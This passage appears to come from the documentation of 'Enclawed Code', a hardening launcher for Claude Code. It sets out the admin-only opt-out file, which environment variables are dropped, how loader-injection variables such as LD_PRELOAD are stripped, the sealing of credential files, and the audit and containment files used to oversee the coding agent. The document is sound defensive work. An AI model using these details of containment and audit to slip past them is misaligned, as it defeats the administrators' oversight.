**Only these framework variables are passed on.** The launcher gives the framework (in its own process and in the hook's session environment) only `ENCLAWED_STATE_DIR`, `ENCLAWED_HOME`, `ENCLAWED_HISTORY_DIR`, `ENCLAWED_FIPS_REQUIRED`, `ENCLAWEDER_HIDRAW`, `ENCLAWEDER_STATE`, `ENCLAWEDER_STATE_DIR`, `ENCLAWEDER_BROKER`, `ENCLAWEDER_DEVICE` and the resolved `ENCLAWED_FLAVOR` and `ENCLAWEDER_ROOT`. Every other `ENCLAWED_*` or `ENCLAWEDER_*` variable in your shell is dropped and named in the `claude-code.launch.opt-outs` audit record (names only), with a warning for the ones that move or send evidence: `ENCLAWEDER_FORENSIC_WEBHOOK`, `ENCLAWEDER_FORENSIC_LOG`, `ENCLAWEDER_AUDIT_PATH`, `ENCLAWEDER_QUEUE_LOG`, `ENCLAWED_AUDIT_PATH`, `ENCLAWED_CLASSIFICATION_SCHEME`, `ENCLAWED_NIX_MODE`. A forensic webhook comes only from the administrator (`forensicWebhook` in the [opt-out file](#admin-only-opt-outs)).

### Admin-only opt-outs

Enclawed Code assumes the account it runs under may be compromised, and anything that account can set (its shell, its files) is a knob an attacker can turn. So the few decisions that loosen a default are read only from an opt-out file an administrator writes, and the internal parameters are not settings at all.

```
/etc/enclawed/enclawed-code-opt-outs.json          (or enclawed-code-opt-outs.json in Claude Code's managed-settings directory, /etc/claude-code on Linux)
{
  "v": 2,
  "projectHooks":    [{ "repo": "/home/alice/src/app", "digest": "<64 hex>", "note": "reviewed 2026-11-22" }],
  "projectCommands": [{ "repo": "/home/alice/src/app", "digest": "<64 hex>" }],
  "reducedContainment": true,
  "hardwareRoot": "optional",
  "forensicWebhook": "https://forensics.example.com/enclaweder",
  "loaderEnv": ["LD_PRELOAD"]
}
```

| Key | Grants |
|---|---|
| `projectHooks` | One repository hook, in one repository (see step 8 of [launching Claude Code](#launching-claude-code)). The refusal prints the entry. A changed hook, or a changed script it runs, needs a new entry. |
| `projectCommands` | One repository command (a command-valued setting or an `.mcp.json` server that would start), in one repository, by digest as above. |
| `reducedContainment` | Start a hardware-root session on Linux although neither the systemd scope nor the subreaper wrapper is available (step 15). macOS uses process tracking and does not need it. |
| `hooks` | One hook from the user's settings, a plugin, a user skill or subagent, or a `--settings` value, by digest (`{ "digest": "<64 hex>" }`, printed by the refusal). It covers the hook entry and every absolute file it names (`~`, `$HOME`, `$CLAUDE_PLUGIN_ROOT` expanded); such a hook runs in every session. |
| `loaderEnv` | Loader-injection variables (`LD_PRELOAD`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`) that may reach claude from the user's shell; without it they are removed from claude's environment (warned and audited). |
| `hardwareRoot` | Exactly `"optional"`: run software-only after a session a now-absent Enclaweder accredited (retiring a device). |
| `forensicWebhook` | An `https` URL (no credentials in it) the framework POSTs the forensic snapshot to on a halt. Never from your shell. |

The file must be owned by root with a mode no wider than 0644, must not be a symlink, and every directory above it must be owned by root and not writable by group or other (`sudo install -d -m 0755 /etc/enclawed`, then `sudo install -m 0644 enclawed-code-opt-outs.json /etc/enclawed/`). Every key is validated: a file that fails the ownership check, is not valid JSON, has an unknown key, a wrong type or another version grants nothing and is named in a warning. On Linux the files are ignored inside a user namespace other than the initial one, where a bind mount can make a user's file look root-owned. Windows has no such file yet: nothing is grantable there. Each start records what was granted and used in a `claude-code.launch.opt-outs` audit record. The earlier names `codenclawed-opt-outs.json` and `enclawde-opt-outs.json` are still read, under the same rules.

**Fixed behavior (no longer settings).** Earlier builds read these from the environment; they are gone, and a shell that still sets one gets a warning on every start (recorded in the audit log): `CODENCLAWED_SCOPE` and `CODENCLAWED_SUBREAPER` (containment always on), `CODENCLAWED_APPROVAL_TTY` (approvals at `/dev/tty`), `CODENCLAWED_ALLOW_PROJECT_OVERLAP` (always refused), `CODENCLAWED_ALLOW_PROJECT_HOOKS` and `CODENCLAWED_ALLOW_PROJECT_COMMANDS` (now per-repository grants above), `CODENCLAWED_ERASE_RECHECKS` (5), `CODENCLAWED_ERASE_WATCH_S` (60 s), `CODENCLAWED_HANDSHAKE_TIMEOUT_S` (30 s), `CODENCLAWED_PREVALIDATE` (always on) and `CODENCLAWED_TEST_OPT_OUT_DIR`. A version 1 opt-out file (`{ "v": 1, "optOuts": { ... } }`) grants nothing. The test suite sets its own stand-ins through a function call in its own entry point (`src/authority.mjs`), which no environment variable or file of an install reaches. Any other `CODENCLAWED_*` or `ENCLAWDE_*` variable (the names of earlier builds) is ignored with a warning: the variables are `ECWCODE_*` now.

### Set by Enclawed Code for claude and its hooks

claude gets the environment of the shell `ecwcode` was started from, with only these differences (checked by `test/interactive-parity.test.mjs`, which compares a stand-in claude's whole environment with the shell's):

| Variable | Value |
|---|---|
| `ECWCODE_SESSION` | `1`. Recorded in `session.start` as `launcher: true`. |
| `ECWCODE_VERSION` | Enclawed Code's version. |
| `ECWCODE_SESSION_MARK` | A random marker of this session, so a halt finds every process the session started. |
| `ENCLAWED_FLAVOR` | The flavor in effect (`open` or `enclaved`). |
| `ENABLE_CLAUDEAI_MCP_SERVERS` | `false` unless your policy admits claude.ai connectors ([MCP admission](#mcp-admission)). |
| `DISABLE_AUTOUPDATER`, `DISABLE_UPDATES` | `1`, also in the generated `--settings` `env`: Claude Code's documented switches for its automatic and manual updates ([setup](https://code.claude.com/docs/en/setup#disable-auto-updates)), so the session stays on the [reviewed version](#what-happens) it started with. Only the session's environment and settings carry them; your own settings are not changed. |
| `PATH` | Your `PATH` with one empty directory of the session appended (nothing is found there, so no command resolves differently); it tells the session's shell snapshot apart. |
| `SHLVL` | Set to `1` only when it is missing or outside 1 to 998. |
| `LD_PRELOAD`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES` | Removed unless an administrator grants them (`loaderEnv`, above). |

With an Enclaweder bound, also: `CLAUDE_SECURESTORAGE_CONFIG_DIR` (Enclawed Code's login directory, where Claude Code keeps the session's own login; [logins and API keys](#claude-logins-and-api-keys-ecwctl-login)), and, on command set 0.5, `CLAUDE_CONFIG_DIR` (the session's private configuration directory, sealed under the device between sessions), the tool-login redirections `GH_CONFIG_DIR`, `NPM_CONFIG_USERCONFIG`, `AWS_SHARED_CREDENTIALS_FILE`, `AWS_CONFIG_FILE`, `CLOUDSDK_CONFIG`, `AZURE_CONFIG_DIR`, `DOCKER_CONFIG`, `KUBECONFIG` and `HF_TOKEN_PATH` (into the session's sealed store), with `GIT_CONFIG_GLOBAL`, `DBUS_SESSION_BUS_ADDRESS` and `GNOME_KEYRING_CONTROL` removed. With an API key sealed under the device, also `ANTHROPIC_UNIX_SOCKET` and `CLAUDE_CODE_OAUTH_TOKEN=ssh-placeholder` (model requests go through Enclawed Code's relay, which adds the key; the placeholder is a fixed non-secret value, not a login), `NODE_EXTRA_CA_CERTS` (your own CA file plus the relay's session CA), and these are removed: `ANTHROPIC_API_KEY`, `ANTHROPIC_AUTH_TOKEN`, `ANTHROPIC_BASE_URL`, `ANTHROPIC_CUSTOM_HEADERS`, the `CLAUDE_CODE_*` token and provider switches (`CLAUDE_CODE_USE_BEDROCK`, `_VERTEX`, `_FOUNDRY`, ...).

### Build only

| Variable | Effect |
|---|---|
| `ENCLAWED_OSS_DIR` | The enclawed-oss checkout `npm run build:framework` builds from (see below). |

---

## Files and directories

`<state>` is `$ENCLAWED_STATE_DIR`, default `~/.enclawed` (`%USERPROFILE%\.enclawed` on Windows).

| Path | Written by | Contents |
|---|---|---|
| `<state>/claude-code/audit.jsonl` | hook, launcher, Enclawed Code's commands | the hash-chained audit log |
| `<state>/claude-code/audit.jsonl.enclaweder-anchor.json` | launcher | offline copy of the device-signed head anchor |
| `<state>/claude-code/enclawed.json` | `policy init` and friends | Enclawed Code's own policy (0600) |
| `<state>/claude-code/config.json` | `policy use` | the `policy use` pointer |
| `<state>/claude-code/auth/` | `auth enroll`, verifications | enrolled security keys and passkeys (public keys, credential ids, counters, attestation summary), failure count, the key-signed unlock ticket (0600 files, 0700 directory) |
| `<state>/claude-code/audit.jsonl.head` | same | the head anchor (newest record hash) |
| `<state>/claude-code/audit.jsonl.lock` | same, transient | append lock |
| `<state>/claude-code/reports/<time>/` | `ecwctl report` | a report you made: `report.txt` and screenshots you chose (0700 directory, 0600 files); nothing reads them back, remove them when sent |
| `<state>/claude-code/claude-version.json` | launcher, doctor | cached `claude --version` |
| `$ENCLAWED_HISTORY_DIR` or `<state>/history/` (`objects/`, `index.jsonl`) | hook, `history restore`, `history prune` | file history, shared with the Enclawed gateway |
| `<runtime dir>/ecwcode-<uid>/s-XXXXXX/` (`session.json`, `settings.json`, `decided/`) and `h-XXXXXX/hw.sock` | launcher | per-session files and the hardware relay, 0700/0600, never inside the project (removed on exit, except for background sessions). `<runtime dir>` is the first of `$XDG_RUNTIME_DIR`, `$TMPDIR`, `/tmp`, `<state>/claude-code` outside the project |
| managed policy (see [policy](#where-it-is-read-from)) | an administrator | read only |
| managed settings: `/etc/claude-code/`, `/Library/Application Support/ClaudeCode/`, `C:\Program Files\ClaudeCode\` (`managed-settings.json`, `managed-settings.d/*.json`) | an administrator | read only (checked structurally) |
| `~/.enclawed/enclawed.json` (or the other config locations) | you | read only |
| Claude Code transcripts named in `session.start` records | Claude Code | read only, by `audit reconcile` |
| `<install>/.enclawed-dev/` | `npm run build:framework` | the framework build Enclawed Code loads (from the `vendor/enclawed-oss` submodule); there is no npm dependency on `enclawed`, and without this build every command says how to build it |

---

## `npm run build:framework`

```
npm run build:framework [-- <path-to-enclawed-oss>]
node scripts/build-dev-framework.mjs [<path-to-enclawed-oss>]
```

The device-evidence features (attestation, the device head anchor) need framework exports added to enclawed-oss in November 2026 (`hardwareRootSigningDevice`, `enclawederHeadAnchor`, `verifyAnchor`, `verifyCert`, `verifyChallenge`); with an older build they report `unavailable` and everything else works.

Builds the `enclawed/framework` entry point of an enclawed-oss checkout into `.enclawed-dev/framework/framework.js` inside this installation, without touching the checkout's own `dist/`. In a git checkout Enclawed Code loads that build; an npm install loads the one the package ships in `framework/` (`build-dev-framework.mjs --shipped`, run by `prepack`: the same bytes from the same pinned commit). It has no npm dependency on `enclawed`. Without the build, or when it lacks an export Enclawed Code needs, every command stops with a message that says how to build or update it, the launcher does not start claude, and the hooks deny every call.

The checkout is, in order of precedence:

1. the path given as the first argument;
2. `ENCLAWED_OSS_DIR` (an empty value counts as unset);
3. the `vendor/enclawed-oss` git submodule, when it contains `src/framework.ts` (the default after `git clone --recurse-submodules`);
4. a sibling checkout, `../enclawed-oss`.

The checkout must have its dependencies installed (`pnpm install`): the script needs its `src/framework.ts` and `node_modules/tsdown`, otherwise it prints `build-dev-framework: <dir> is not an installed enclawed-oss checkout` and exits 1. It removes and rebuilds `.enclawed-dev/framework/`, points `.enclawed-dev/node_modules` (a symlink) at the checkout's `node_modules`, writes `.enclawed-dev/tsdown.config.mjs`, and runs tsdown from the checkout. On success it prints `build-dev-framework: built <path>`; a failed build exits with tsdown's status.
